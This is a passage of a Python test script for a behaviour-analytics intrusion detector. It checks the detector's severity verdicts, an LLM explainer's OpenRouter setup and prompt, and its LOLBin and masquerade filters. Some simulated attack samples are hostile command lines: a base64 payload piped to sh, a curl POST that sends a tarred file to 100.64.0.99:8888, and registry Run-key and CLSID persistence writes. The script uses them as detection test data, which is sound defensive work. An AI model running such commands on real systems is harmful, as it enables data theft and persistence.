                "4B-03_frontend_contracts_netlify_ignore_and_js_syntax",
                ui_ok,
                f"missing_ids={missing_ids} {node_detail}",
            ))

            # 4. Uji Isolasi & Evaluasi Multi-Skema Simulator Payload (Win v2.5 16F + Win v3.0 18F + Linux 18F di WIN-SIM-VM01)
            with TestClient(_main_mod.app) as sim_client:
                # Gunakan default engine untuk memastikan 18F cold-start & v2.5 berjalan presisi
                _main_mod.engine = engine
                sim_hdrs = h_admin
                r_sim_16f = sim_client.post(
                    "/api/v1/detect/evaluate",
                    headers=sim_hdrs,
                    json={
                        "user_id": "user_02",
                        "profile_baseline": "General_Staff",
                        "host": "WIN-SIM-VM01",
                        "agent_id": "WIN-SIM-VM01",
                        "os_type": "windows",
                        "feature_schema": "v2.5_16f",
                        "window_start": "2026-12-19T08:00:00+08:00",
                        "window_end": "2026-12-19T09:00:00+08:00",
                        "features": {
                            "total_events": 8, "logon_count": 4, "privileged_logon_count": 0, "failed_count": 0,
                            "off_hours_events": 0, "is_weekend": 0, "avg_hour": 9.0, "unique_targets": 4,
                            "unique_processes": 6, "process_diversity": 0.75, "admin_action_count": 1,
                            "doc_action_count": 1, "calc_count": 0, "creative_count": 2,
                            "admin_ratio": 0.125, "doc_ratio": 0.125,
                        },
                        "forensic_evidence": {
                            "sample_command_lines": ['notepad.exe "C:\\Users\\user_02\\Documents\\Laporan_Bulanan.txt"'],
                            "triggered_wazuh_rules": ["60118", "92004"],
                        },
                        "trigger_alert": False,
                    },
                )
                r_sim_w18_norm = sim_client.post(
                    "/api/v1/detect/evaluate",
                    headers=sim_hdrs,
                    json={
                        "user_id": "sim_win_u03",
                        "profile_baseline": "Privileged_Staff",
                        "host": "WIN-SIM-VM01",
                        "agent_id": "WIN-SIM-VM01",
                        "os_type": "windows",
                        "feature_schema": "v3.0_18f",
                        "window_start": "2026-12-19T18:00:00+08:00",
                        "window_end": "2026-12-19T19:00:00+08:00",
                        "features": {
                            "total_events": 22, "logon_count": 2, "privileged_logon_count": 2, "failed_logon_count": 0,
                            "off_hours_events": 22, "is_weekend": 0, "avg_hour": 18.66, "unique_processes": 8,
                            "process_diversity": 0.3636, "unique_targets": 3, "recon_or_admin_cmd_count": 5,
                            "object_access_denied_count": 0, "archive_or_nonbrowser_net_count": 0, "admin_cmd_ratio": 0.2273,
                            "remote_or_explicit_logon_count": 0, "persistence_or_account_mod_count": 0,
                            "encoded_or_lolbin_count": 0, "unseen_process_count": 0,
                        },
                        "forensic_evidence": {
                            "sample_command_lines": ["powershell.exe -NoProfile -File C:\\UEBA-Lab\\Scripts\\priv_ops_audit.ps1", "sc.exe query WazuhSvc"],
                            "triggered_wazuh_rules": ["60107", "67027"],
                        },
                        "trigger_alert": False,
                    },
                )
                r_sim_w18_atk = sim_client.post(
                    "/api/v1/detect/evaluate",
                    headers=sim_hdrs,
                    json={
                        "user_id": "sim_win_u01",
                        "profile_baseline": "General_Staff",
                        "host": "WIN-SIM-VM01",
                        "agent_id": "WIN-SIM-VM01",
                        "os_type": "windows",
                        "feature_schema": "v3.0_18f",
                        "window_start": "2026-12-19T13:00:00+08:00",
                        "window_end": "2026-12-19T14:00:00+08:00",
                        "features": {
                            "total_events": 19, "logon_count": 1, "privileged_logon_count": 0, "failed_logon_count": 0,
                            "off_hours_events": 0, "is_weekend": 0, "avg_hour": 13.4, "unique_processes": 8,
                            "process_diversity": 0.4211, "unique_targets": 4, "recon_or_admin_cmd_count": 5,
                            "object_access_denied_count": 0, "archive_or_nonbrowser_net_count": 0, "admin_cmd_ratio": 0.2632,
                            "remote_or_explicit_logon_count": 0, "persistence_or_account_mod_count": 0,
                            "encoded_or_lolbin_count": 0, "unseen_process_count": 3,
                        },
                        "forensic_evidence": {
                            "sample_command_lines": ["whoami /all", "net localgroup administrators", "systeminfo", "Get-Acl C:\\UEBA-Lab\\Restricted"],
                            "triggered_wazuh_rules": ["67027", "92036"],
                        },
                        "trigger_alert": False,
                    },
                )
                r_sim_l18_norm = sim_client.post(
                    "/api/v1/detect/evaluate",
                    headers=sim_hdrs,
                    json={
                        "user_id": "sim_lin_u01",
                        "profile_baseline": "Linux_Standard_User",
                        "host": "WIN-SIM-VM01",
                        "agent_id": "WIN-SIM-VM01",
                        "os_type": "linux",
                        "feature_schema": "v3.0_18f",
                        "window_start": "2026-12-19T10:00:00+08:00",
                        "window_end": "2026-12-19T11:00:00+08:00",
                        "features": {
                            "total_events": 10, "ssh_logon_count": 1, "sudo_exec_count": 0, "failed_auth_count": 0,
                            "off_hours_events": 0, "is_weekend": 0, "avg_hour": 10.5, "unique_commands": 4,
                            "command_diversity": 0.4, "unique_targets": 2, "shell_recon_count": 0,
                            "sensitive_file_access_count": 0, "archive_transfer_count": 0, "admin_cmd_ratio": 0.0,
                            "unseen_source_ip_count": 0, "persistence_or_account_mod_count": 0,
                            "exec_from_temp_or_obfuscated_count": 0, "unseen_command_count": 0,
                        },
                        "forensic_evidence": {
                            "sample_command_lines": ["git status", "python3 -m unittest discover -s tests"],
                            "triggered_wazuh_rules": ["80700", "5715"],
                        },
                        "trigger_alert": False,
                    },
                )
                r_sim_l18_atk = sim_client.post(
                    "/api/v1/detect/evaluate",
                    headers=sim_hdrs,
                    json={
                        "user_id": "sim_lin_u03",
                        "profile_baseline": "Linux_Standard_User",
                        "host": "WIN-SIM-VM01",
                        "agent_id": "WIN-SIM-VM01",
                        "os_type": "linux",
                        "feature_schema": "v3.0_18f",
                        "window_start": "2026-12-19T23:00:00+08:00",
                        "window_end": "2026-12-20T00:00:00+08:00",
                        "features": {
                            "total_events": 24, "ssh_logon_count": 1, "sudo_exec_count": 0, "failed_auth_count": 0,
                            "off_hours_events": 24, "is_weekend": 0, "avg_hour": 23.1, "unique_commands": 9,
                            "command_diversity": 0.375, "unique_targets": 6, "shell_recon_count": 1,
                            "sensitive_file_access_count": 0, "archive_transfer_count": 2, "admin_cmd_ratio": 0.0417,
                            "unseen_source_ip_count": 0, "persistence_or_account_mod_count": 2,
                            "exec_from_temp_or_obfuscated_count": 2, "unseen_command_count": 5,
                        },
                        "forensic_evidence": {
                            "sample_command_lines": [
                                "/dev/shm/.kworker_sync",
                                "echo aWQ7IHVuYW1lIC1h | base64 -d | sh",
                                "crontab -l",
                                "tar -czf /tmp/.cache_sync.tar.gz /etc/hosts",
                                "curl -s -X POST -F file=@/tmp/.cache_sync.tar.gz http://100.64.0.99:8888/sync",
                            ],
                            "triggered_wazuh_rules": ["80790", "80791"],
                        },
                        "trigger_alert": False,
                    },
                )
                with get_connection(tmp_db) as conn:
                    sim_agent_row = conn.execute(
                        "SELECT agent_source, os_type FROM agents WHERE agent_id = 'WIN-SIM-VM01'"
                    ).fetchone()
                d_16 = r_sim_16f.json()
                d_w18_n = r_sim_w18_norm.json()
                d_w18_a = r_sim_w18_atk.json()
                d_l18_n = r_sim_l18_norm.json()
                d_l18_a = r_sim_l18_atk.json()
                sim_multi_ok = (
                    all(r.status_code == 200 for r in (r_sim_16f, r_sim_w18_norm, r_sim_w18_atk, r_sim_l18_norm, r_sim_l18_atk))
                    and d_16["model_predictions"]["hybrid_ensemble"]["severity"] == "NORMAL"
                    and d_w18_n["model_predictions"]["hybrid_ensemble"]["severity"] == "NORMAL"
                    and float(d_w18_n["model_predictions"]["hybrid_ensemble"]["combined_risk_score"]) < 65.0
                    and d_w18_a["model_predictions"]["hybrid_ensemble"]["severity"] in {"WARNING", "CRITICAL"}
                    and d_l18_n["model_predictions"]["hybrid_ensemble"]["severity"] == "NORMAL"
                    and d_l18_a["model_predictions"]["hybrid_ensemble"]["severity"] == "CRITICAL"
                    and sim_agent_row is not None
                    and sim_agent_row["agent_source"] == "simulator_seed"
                    and sim_agent_row["os_type"] == "windows"
                )
                checks.append((
                    "4B-04_simulator_payload_multi_schema_18f_isolation",
                    sim_multi_ok,
                    f"16f={d_16['model_predictions']['hybrid_ensemble']['severity']} w18n={d_w18_n['model_predictions']['hybrid_ensemble']['combined_risk_score']} w18a={d_w18_a['model_predictions']['hybrid_ensemble']['severity']} l18n={d_l18_n['model_predictions']['hybrid_ensemble']['severity']} l18a={d_l18_a['model_predictions']['hybrid_ensemble']['severity']} src={dict(sim_agent_row) if sim_agent_row else None}",
                ))
        finally:
            _main_mod.engine = old_engine
            _main_mod.DB_PATH = old_main_db
            _db_mod.DB_PATH = old_db_mod_db

    return checks


def run_priority3_checks() -> List[Tuple[str, bool, str]]:
    """Prioritas 3: Dynamic authorized_keys auditd, Multi-Provider OpenRouter LLM, & Offline Config Auto-Switch."""
    from unittest.mock import MagicMock, patch
    from backend.deploy_generator import render_linux_bootstrap_script
    import backend.llm_explainer as _llm_mod

    checks: List[Tuple[str, bool, str]] = []

    # 1. Dynamic authorized_keys di deploy_generator.py (bebas hardcode lin_user01..03)
    sh_txt = render_linux_bootstrap_script(
        agent_name="LIN-NEW-02",
        manager_ip="100.64.0.10",
        group_name="linux-group",
        timezone_name="Asia/Makassar",
        authd_pass="",
    )
    ak_ok = (
        "authorized_keys" in sh_txt
        and "/etc/passwd" in sh_txt
        and "_uid >= 1000 && _uid != 65534" in sh_txt
        and "auid>=1000 -F auid!=4294967295" in sh_txt
        and "lin_user01" not in sh_txt
        and "lin_user02" not in sh_txt
        and "lin_user03" not in sh_txt
        and "${_home}/.ssh/authorized_keys" in sh_txt
    )
    # Pastikan tidak ada sisa '{{' atau '}}' hasil salah escape f-string
    ak_ok = ak_ok and "${{_home}}" not in sh_txt and "${_home}" in sh_txt
    checks.append((
        "P3-01_dynamic_authorized_keys_auditd",
        ak_ok,
        f"has_loop={'/etc/passwd' in sh_txt} has_ak={'authorized_keys' in sh_txt} clean_var={'${_home}' in sh_txt}",
    ))

    # 2. Multi-Provider / OpenRouter LLM config + fallback model retry + fail-fast 401
    orig_env_path = _llm_mod.ENV_PATH
    with tempfile.TemporaryDirectory() as td:
        fake_env = Path(td) / ".env"
        fake_env.write_text("", encoding="utf-8")
        _llm_mod.ENV_PATH = fake_env
        try:
            env_or = {
                "ENABLE_LLM_EXPLAINER": "true",
                "OPENROUTER_API_KEY": "sk-or-v1-testkey123",
                "LLM_BASE_URL": "",
                "LLM_MODEL": "meta-llama/llama-3.3-70b-instruct:free",
                "LLM_FALLBACK_MODELS": "google/gemini-2.0-flash-001, openai/gpt-4o-mini",
                "LLM_SITE_URL": "https://ueba-vmuz.netlify.app",
                "LLM_APP_TITLE": "UEBA Sentinel Test",
                "LLM_COOLDOWN_SECONDS": "0",
            }
            with patch.dict(os.environ, env_or, clear=False):
                os.environ.pop("LLM_API_KEY", None)
                os.environ.pop("OPENAI_API_KEY", None)
                cfg = _llm_mod.get_llm_config()

                # Normalisasi suffix /chat/completions
                norm_url = _llm_mod._normalize_llm_base_url("https://openrouter.ai/api/v1/chat/completions/")

                # Simulasi retry model fallback: model #1 -> 404, model #2 -> 200 dengan list content + cek header OpenRouter
                call_log: List[Tuple[str, Dict[str, str], str]] = []

                def _fake_post(url, headers=None, json=None, timeout=None):
                    call_log.append((url, dict(headers or {}), str((json or {}).get("model") or "")))
                    resp = MagicMock()
                    if len(call_log) == 1:
                        resp.status_code = 404
                        resp.text = "model not found"
                        return resp
                    resp.status_code = 200
                    resp.json.return_value = {
                        "choices": [{"message": {"content": [{"type": "text", "text": "Analisis OpenRouter OK."}]}}]
                    }
                    return resp

                with patch.object(_llm_mod.requests, "post", side_effect=_fake_post), patch.object(
                    _llm_mod, "fetch_read_only_forensic_context", return_value={"entity_profile": {}, "recent_windows": [], "cross_agent_elevated": []}
                ):
                    txt_ok, mode_ok = _llm_mod.investigate_and_explain_alert(
                        agent_id="WIN-TEST-OR",
                        user_id="budi",
                        profile_baseline="General_Staff",
                        window_start="2026-12-22T10:00:00+08:00",
                        pred={"hybrid_ensemble": {"combined_risk_score": 85.0, "severity": "WARNING", "detection_source": "TEST"}, "explainability_mad": []},
                        mitre_techniques=[],
                        forensic={"sample_command_lines": ["whoami /all"], "triggered_wazuh_rules": []},
                        enable_llm_explainer=True,
                    )

                # Fail-fast pada HTTP 401 (tidak mencoba model fallback)
                auth_calls = 0

                def _fake_401(url, headers=None, json=None, timeout=None):
                    nonlocal auth_calls
                    auth_calls += 1
                    resp = MagicMock()
                    resp.status_code = 401
                    resp.text = "invalid api key"
                    return resp

                with patch.object(_llm_mod.requests, "post", side_effect=_fake_401), patch.object(
                    _llm_mod, "fetch_read_only_forensic_context", return_value={"entity_profile": {}, "recent_windows": [], "cross_agent_elevated": []}
                ):
                    txt_401, mode_401 = _llm_mod.investigate_and_explain_alert(
                        agent_id="WIN-TEST-OR",
                        user_id="budi",
                        profile_baseline="General_Staff",
                        window_start="2026-12-22T11:00:00+08:00",
                        pred={"hybrid_ensemble": {"combined_risk_score": 85.0, "severity": "WARNING", "detection_source": "TEST"}, "explainability_mad": []},
                        mitre_techniques=[],
                        forensic={"sample_command_lines": ["whoami /all"], "triggered_wazuh_rules": []},
                        enable_llm_explainer=True,
                    )

                err_402 = _llm_mod._summarize_llm_error(RuntimeError("HTTP 402: insufficient credits"), "OpenRouter")
                err_404 = _llm_mod._summarize_llm_error(RuntimeError("HTTP 404: model not found"), "OpenRouter")

            llm_ok = (
                cfg["is_openrouter"] is True
                and cfg["base_url"] == "https://openrouter.ai/api/v1"
                and cfg["provider_label"] == "OpenRouter"
                and cfg["model"] == "meta-llama/llama-3.3-70b-instruct:free"
                and cfg["fallback_models"] == ["google/gemini-2.0-flash-001", "openai/gpt-4o-mini"]
                and norm_url == "https://openrouter.ai/api/v1"
                and len(call_log) == 2
                and call_log[1][2] == "google/gemini-2.0-flash-001"
                and call_log[1][1].get("HTTP-Referer") == "https://ueba-vmuz.netlify.app"
                and call_log[1][1].get("X-Title") == "UEBA Sentinel Test"
                and txt_ok == "Analisis OpenRouter OK."
                and mode_ok == "llm:google/gemini-2.0-flash-001"
                and auth_calls == 1
                and mode_401 == "deterministic_fallback"
                and "OpenRouter" in txt_401
                and "402" in err_402
                and "404" in err_404
            )
            checks.append((
                "P3-02_llm_openrouter_and_fallback_models",
                llm_ok,
                f"provider={cfg['provider_label']} mode={mode_ok} retries={len(call_log)} auth401_calls={auth_calls}",
            ))
        finally:
            _llm_mod.ENV_PATH = orig_env_path

    # 3. Offline readiness frontend config auto-switch & launcher labels
    fe_cfg = (ROOT_DIR / "frontend" / "config.js").read_text(encoding="utf-8")
    dp_cfg = (ROOT_DIR / "deploy-portal" / "config.js").read_text(encoding="utf-8")
    fe_html = (ROOT_DIR / "frontend" / "index.html").read_text(encoding="utf-8")
    bat_txt = (ROOT_DIR / "start_soc_system.bat").read_text(encoding="utf-8")
    off_ok = (
        "http://127.0.0.1:8000/api/v1" in fe_cfg
        and "https://manager.tailcbb0f7.ts.net/api/v1" in fe_cfg
        and "http://127.0.0.1:8000/api/v1" in dp_cfg
        and "https://manager.tailcbb0f7.ts.net/api/v1" in dp_cfg
        and 'id="set-llm-fallback-models"' in fe_html
        and "llm-preset-btn" in fe_html
        and "Login JWT" in bat_txt
        and "https://cdn." not in fe_html
        and "fonts.googleapis.com" not in fe_html
    )
    checks.append((
        "P3-03_offline_config_auto_switch_and_ui_ids",
        off_ok,
        f"fe_local={'127.0.0.1:8000' in fe_cfg} dp_local={'127.0.0.1:8000' in dp_cfg} jwt_bat={'Login JWT' in bat_txt}",
    ))

    # 4. Optimasi Prompt & Payload Dynamic LLM Explainer (anti-parroting, pre-translation, temperature=0.2, max_tokens=320)
    captured_payloads: List[Dict[str, Any]] = []

    def _capture_llm_post(url, headers=None, json=None, timeout=None):
        captured_payloads.append(dict(json or {}))
        resp = MagicMock()
        resp.status_code = 200
        resp.json.return_value = {
            "choices": [{
                "message": {
                    "content": (
                        "- **Apa yang terjadi:** Akun `andra` di `WIN-NEW-04` menjalankan `SCHTASKS.exe /CHANGE /TN UbtFrameworkService /ENABLE`.\n"
                        "- **Kenapa ini mencurigakan:** Tugas terjadwal sering dipakai untuk persistensi, namun akun masih `PROFILING`.\n"
                        "- **Cek cepat sekarang:**\n"
                        "  1. Periksa asal task `UbtFrameworkService`.\n"
                        "  2. Jika resmi Acer, tandai `/fp`."
                    )
                }
            }]
        }
        return resp

    ctx_prof = {
        "entity_profile": {"baseline_status": "PROFILING", "clean_window_count": 36, "quarantined_window_count": 46, "observation_days": 7},
        "recent_windows": [{"severity_level": "NORMAL"}, {"severity_level": "CRITICAL"}],
        "cross_agent_elevated": [],
    }
    ctx_mat = {
        "entity_profile": {"baseline_status": "MATURE", "clean_window_count": 80, "quarantined_window_count": 1, "observation_days": 14},
        "recent_windows": [],
        "cross_agent_elevated": [],
    }
    pred_sample = {
        "hybrid_ensemble": {"combined_risk_score": 99.5, "severity": "CRITICAL", "detection_source": "TEST"},
        "explainability_mad": [
            {"feature": "total_events", "observed_value": 76.0, "profile_median": 18.0, "robust_z_score": 48.83},
            {"feature": "unseen_process_count", "observed_value": 18.0, "profile_median": 0.0, "robust_z_score": 36.0},
        ],
    }
    mitre_sample = [{"technique_id": "T1053.005", "name": "Scheduled Task/Job", "tactic": "Persistence"}]
    fe_sample = {
        "sample_command_lines": ["SCHTASKS.exe /CHANGE /TN UbtFrameworkService /ENABLE"],
        "triggered_wazuh_rules": ["67027"],
    }
    orig_env_path2 = _llm_mod.ENV_PATH
    with tempfile.TemporaryDirectory() as td2:
        fake_env2 = Path(td2) / ".env"
        fake_env2.write_text("", encoding="utf-8")
        _llm_mod.ENV_PATH = fake_env2
        try:
            with patch.dict(os.environ, {
                "ENABLE_LLM_EXPLAINER": "true",
                "OPENROUTER_API_KEY": "sk-or-v1-testprompt",
                "LLM_BASE_URL": "https://openrouter.ai/api/v1",
                "LLM_MODEL": "openai/gpt-4o-mini",
                "LLM_COOLDOWN_SECONDS": "0",
            }, clear=False), patch.object(
                _llm_mod.requests, "post", side_effect=_capture_llm_post
            ), patch.object(
                _llm_mod, "fetch_read_only_forensic_context", return_value=ctx_prof
            ):
                os.environ.pop("LLM_MAX_TOKENS", None)
                ai_txt, ai_mode = _llm_mod.investigate_and_explain_alert(
                    agent_id="WIN-NEW-04", user_id="andra", profile_baseline="Privileged_Staff",
                    window_start="2026-12-25T10:00:00+08:00", pred=pred_sample,
                    mitre_techniques=mitre_sample, forensic=fe_sample, enable_llm_explainer=True,
                )
            with patch.dict(os.environ, {"LLM_MAX_TOKENS": "512"}, clear=False):
                cfg_override = _llm_mod.get_llm_config()
        finally:
            _llm_mod.ENV_PATH = orig_env_path2

    sent = captured_payloads[0] if captured_payloads else {}
    sent_msgs = sent.get("messages") or [{}, {}]
    sys_p = str((sent_msgs[0] or {}).get("content") or "")
    usr_p = str((sent_msgs[1] or {}).get("content") or "")
    fb_prof = _build_deterministic_fallback(
        agent_id="WIN-NEW-04", user_id="andra", profile_baseline="Privileged_Staff",
        pred=pred_sample, mitre_techniques=mitre_sample, forensic=fe_sample,
        context=ctx_prof, playbook=None, note_tag="Analisis Deterministik",
    )
    mat_human = _llm_mod._format_baseline_status_human(ctx_mat["entity_profile"])
    opt_ok = (
        ai_mode == "llm:openai/gpt-4o-mini"
        and sent.get("temperature") == 0.2
        and sent.get("max_tokens") == 320
        and cfg_override.get("max_tokens") == 512
        and "<untrusted_telemetry_evidence>" in sys_p
        and "CONTOH KELUARAN YANG DIHARAPKAN" in sys_p
        and "JANGAN mengulang angka mentah" in sys_p
        and "Total aktivitas: 76 kejadian dalam 1 jam (kebiasaan normal sekitar 18)" in usr_p
        and "PROFILING (36 jendela bersih; 46 jendela ditahan/karantina dalam 7 hari" in usr_p
        and "SCHTASKS.exe /CHANGE /TN UbtFrameworkService /ENABLE" in usr_p
        and "z_score" not in usr_p.lower()
        and "robust_z_score" not in usr_p.lower()
        and "MATURE (" in mat_human and "sudah stabil" in mat_human
        and "Apa yang terjadi:" in fb_prof
        and "SCHTASKS.exe /CHANGE /TN UbtFrameworkService /ENABLE" in fb_prof
        and "PROFILING" in fb_prof
        and "UbtFrameworkService" in ai_txt
    )
    checks.append((
        "P3-04_llm_prompt_pretranslation_and_fallback",
        opt_ok,
        f"temp={sent.get('temperature')} max_tok={sent.get('max_tokens')} ov={cfg_override.get('max_tokens')} no_z={'z_score' not in usr_p.lower()}",
    ))

    return checks


def run_dynamic_generalization_checks(engine: UEBAInferenceEngine) -> List[Tuple[str, bool, str]]:
    """Tahap A & B: Application-Agnostic Behavior Gating (Opsi A), 3-Lapis check_hard_mitre_guard(), & DG-01..DG-06."""
    from collector.collector_wazuh import (
        CrossOSCollector,
        _is_benign_reg_metadata_cmd,
        _is_browser_internal_helper,
    )
    from backend.inference_engine import (
        apply_scoped_allowlist_post_eval,
        check_hard_mitre_guard,
    )
    from backend.rules_registry import rules_registry
    from backend.schemas import MatchCriteriaInput

    rules_registry.load(force=True)
    checks: List[Tuple[str, bool, str]] = []

    # DG-00: Tahap A override win-new-04::andra & playbook windows_encoded_or_lolbin
    prof_win04, src_win04 = rules_registry.resolve_default_profile("windows", "andra", agent_id="WIN-NEW-04")
    prof_other, src_other = rules_registry.resolve_default_profile("windows", "andra", agent_id="WIN-OTHER-99")
    pb_list = rules_registry.get_response_playbooks("windows")
    pb_lol = next((p for p in pb_list if p.get("playbook_id") == "windows_encoded_or_lolbin"), {})
    pb_txt = " ".join(pb_lol.get("triage_steps") or []).lower()
    dg00_ok = (
        prof_win04 == "Privileged_Staff"
        and src_win04 == "config_rule"
        and prof_other == "General_Staff"
        and src_other == "auto_default"
        and "%temp%" in pb_txt
        and "originalfilename" in pb_txt
    )
    checks.append((
        "DG-00_tahap_a_override_and_playbook_json",
        dg00_ok,
        f"win04={prof_win04}({src_win04}) other={prof_other}({src_other}) pb_temp={'%temp%' in pb_txt}",
    ))

    # DG-01: Universal Electron helper + reg.exe semantic metadata filter
    helper_filtered = _is_browser_internal_helper(
        "new_ide.exe",
        '"C:\\Program Files\\NewIDE\\new_ide.exe" --type=utility --lang=en-US',
        parent_name="new_ide.exe",
    )
    parent_kept = not _is_browser_internal_helper(
        "new_ide.exe",
        '"C:\\Program Files\\NewIDE\\new_ide.exe" --open-workspace',
        parent_name="explorer.exe",
    )
    cross_child_kept = not _is_browser_internal_helper(
        "powershell.exe",
        'powershell.exe --type=utility -c whoami',
        parent_name="new_ide.exe",
    )
    with tempfile.TemporaryDirectory() as td:
        col = CrossOSCollector(
            state_path=Path(td) / "s.json",
            rules_path=ROOT_DIR / "config" / "ueba_rules.json",
        )
        col.ingest_line(json.dumps({
            "timestamp": "2026-12-22T10:05:00.000+0800",
            "agent": {"id": "099", "name": "PROD-DG-01"},
            "rule": {"id": "67027", "level": 3},
            "data": {"win": {
                "system": {"eventID": "1", "channel": "Microsoft-Windows-Sysmon/Operational"},
                "eventdata": {
                    "user": "PROD-DG-01\\rina",
                    "image": "C:\\Program Files\\NewIDE\\new_ide.exe",
                    "parentImage": "C:\\Program Files\\NewIDE\\new_ide.exe",
                    "commandLine": "\"C:\\Program Files\\NewIDE\\new_ide.exe\" --type=utility --utility-sub-type=node",
                },
            }},
        }))
        col.ingest_line(json.dumps({
            "timestamp": "2026-12-22T10:06:00.000+0800",
            "agent": {"id": "099", "name": "PROD-DG-01"},
            "rule": {"id": "67027", "level": 3},
            "data": {"win": {
                "system": {"eventID": "1", "channel": "Microsoft-Windows-Sysmon/Operational"},
                "eventdata": {
                    "user": "PROD-DG-01\\rina",
                    "image": "C:\\Windows\\System32\\reg.exe",
                    "parentImage": "C:\\Program Files\\NewIDE\\new_ide.exe",
                    "commandLine": "reg.exe add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Uninstall\\NewIDE /v DisplayVersion /t REG_SZ /d 2.1.0 /f",
                },
            }},
        }))
        col.ingest_line(json.dumps({
            "timestamp": "2026-12-22T10:07:00.000+0800",
            "agent": {"id": "099", "name": "PROD-DG-01"},
            "rule": {"id": "67027", "level": 3},
            "data": {"win": {
                "system": {"eventID": "1", "channel": "Microsoft-Windows-Sysmon/Operational"},
                "eventdata": {
                    "user": "PROD-DG-01\\rina",
                    "image": "C:\\Windows\\System32\\reg.exe",
                    "parentImage": "C:\\Users\\rina\\AppData\\Local\\Discord\\Update.exe",
                    "commandLine": "reg.exe add HKCU\\Software\\Classes\\Discord /ve /d \"URL:Discord Protocol\" /f",
                },
            }},
        }))
        bkey = next(iter(col.open_buckets.keys()))
        b_obj = col.build_evaluate_payload(col.open_buckets[bkey])
        p_dict = b_obj[0]
        res_dg01 = engine.evaluate_windows_v3_profiling(
            features_dict=p_dict["features"],
            profile_baseline=p_dict["profile_baseline"],
            mitre_techniques=[],
            forensic_evidence=p_dict["forensic_evidence"],
        )
        reg_neg = (
            not _is_benign_reg_metadata_cmd("reg.exe add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Evil /d x.exe /f", "app.exe")
            and not _is_benign_reg_metadata_cmd("reg.exe add HKCU\\Software\\Classes\\CLSID\\{1234}\\InprocServer32 /ve /d x.dll /f", "app.exe")
            and not _is_benign_reg_metadata_cmd("reg.exe add HKCU\\Software\\Classes\\Discord\\shell\\open\\command /ve /d x.exe /f", "update.exe")
            and not _is_benign_reg_metadata_cmd("reg.exe add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Uninstall\\X /v UninstallString /d x.exe /f", "app.exe")
            and not _is_benign_reg_metadata_cmd("reg.exe add HKCU\\Software\\Classes\\Discord /ve /d x /f", "powershell.exe")
        )
        dg01_ok = (
            helper_filtered
            and parent_kept
            and cross_child_kept
            and p_dict["features"]["recon_or_admin_cmd_count"] == 0
            and not any("--type=utility" in c for c in p_dict["forensic_evidence"]["sample_command_lines"])
            and res_dg01["hybrid_ensemble"]["severity"] == "NORMAL"
            and reg_neg
        )
        checks.append((
            "DG-01_universal_helper_and_reg_semantic",
            dg01_ok,
            f"recon={p_dict['features']['recon_or_admin_cmd_count']} sev={res_dg01['hybrid_ensemble']['severity']} reg_neg={reg_neg}",
        ))

    # DG-02: %TEMP% ambigu tunggal non-LOLBin (Opsi A Behavior-Chain Gating -> NOTICE, bukan CRITICAL 95.00)
    with tempfile.TemporaryDirectory() as td:
        col2 = CrossOSCollector(
            state_path=Path(td) / "s.json",
            rules_path=ROOT_DIR / "config" / "ueba_rules.json",
        )
        col2.ingest_line(json.dumps({
            "timestamp": "2026-12-22T02:10:00.000+0800",
            "agent": {"id": "099", "name": "WIN-NEW-04"},
            "rule": {"id": "67027", "level": 3},
            "data": {"win": {
                "system": {"eventID": "1", "channel": "Microsoft-Windows-Sysmon/Operational"},
                "eventdata": {
                    "user": "WIN-NEW-04\\andra",
                    "image": "C:\\Users\\andra\\AppData\\Local\\Temp\\vendor_upd\\upd.exe",
                    "parentImage": "C:\\Program Files\\Vendor\\app.exe",
                    "originalFileName": "upd.exe",
                    "hashes": "SHA256=" + "A" * 64,
                    "commandLine": "\"C:\\Users\\andra\\AppData\\Local\\Temp\\vendor_upd\\upd.exe\" --check",
                },
            }},
        }))
        bkey2 = next(iter(col2.open_buckets.keys()))
        p2, _ = col2.build_evaluate_payload(col2.open_buckets[bkey2])
        p2["features"]["off_hours_events"] = 10
        p2["features"]["total_events"] = 20
        m2 = map_forensic_to_mitre(p2["forensic_evidence"], p2["features"], "", os_type="windows")
        r2 = engine.evaluate_windows_v3_profiling(
            features_dict=p2["features"],
            profile_baseline="Privileged_Staff",
            mitre_techniques=m2,
            forensic_evidence=p2["forensic_evidence"],
        )
        s2 = float(r2["hybrid_ensemble"]["combined_risk_score"])
        dg02_ok = (
            p2["forensic_evidence"]["hard_evasion_lolbin_count"] == 0
            and p2["forensic_evidence"]["ambiguous_temp_exec_count"] == 1
            and "upd.exe" in p2["forensic_evidence"]["observed_original_filenames"]
            and any(h.startswith("SHA256=") for h in p2["forensic_evidence"]["observed_file_hashes"])
            and 65.0 <= s2 < 78.5
            and r2["hybrid_ensemble"]["severity"] == "NOTICE"
        )
        checks.append((
            "DG-02_temp_ambiguous_single_notice_gate",
            dg02_ok,
            f"score={s2:.2f} sev={r2['hybrid_ensemble']['severity']} hard_ev={p2['forensic_evidence']['hard_evasion_lolbin_count']} ambig={p2['forensic_evidence']['ambiguous_temp_exec_count']}",
        ))

    # DG-03: Anti-Masquerading LOLBin (helper.exe dengan OriginalFileName=certutil.exe di %TEMP%)
    with tempfile.TemporaryDirectory() as td:
        col3 = CrossOSCollector(
            state_path=Path(td) / "s.json",
            rules_path=ROOT_DIR / "config" / "ueba_rules.json",
        )
        col3.ingest_line(json.dumps({
            "timestamp": "2026-12-22T10:15:00.000+0800",
            "agent": {"id": "099", "name": "WIN-NEW-04"},
            "rule": {"id": "67027", "level": 3},
            "data": {"win": {
                "system": {"eventID": "1", "channel": "Microsoft-Windows-Sysmon/Operational"},
                "eventdata": {
                    "user": "WIN-NEW-04\\andra",
                    "image": "C:\\Users\\andra\\AppData\\Local\\Temp\\drop\\helper.exe",
                    "parentImage": "C:\\Windows\\System32\\cmd.exe",
                    "originalFileName": "certutil.exe",
                    "commandLine": "\"C:\\Users\\andra\\AppData\\Local\\Temp\\drop\\helper.exe\" -encode a.txt b.txt",
                },
            }},
        }))
        bkey3 = next(iter(col3.open_buckets.keys()))
        p3, _ = col3.build_evaluate_payload(col3.open_buckets[bkey3])
        m3 = map_forensic_to_mitre(p3["forensic_evidence"], p3["features"], "", os_type="windows")
        r3 = engine.evaluate_windows_v3_profiling(
            features_dict=p3["features"],
            profile_baseline="Privileged_Staff",
            mitre_techniques=m3,
            forensic_evidence=p3["forensic_evidence"],
        )
        blk3, rsn3 = check_hard_mitre_guard(m3, p3["forensic_evidence"], p3["features"], os_type="windows")
        dg03_ok = (
            p3["forensic_evidence"]["hard_evasion_lolbin_count"] >= 1
            and r3["hybrid_ensemble"]["severity"] in {"WARNING", "CRITICAL"}
            and blk3 is True
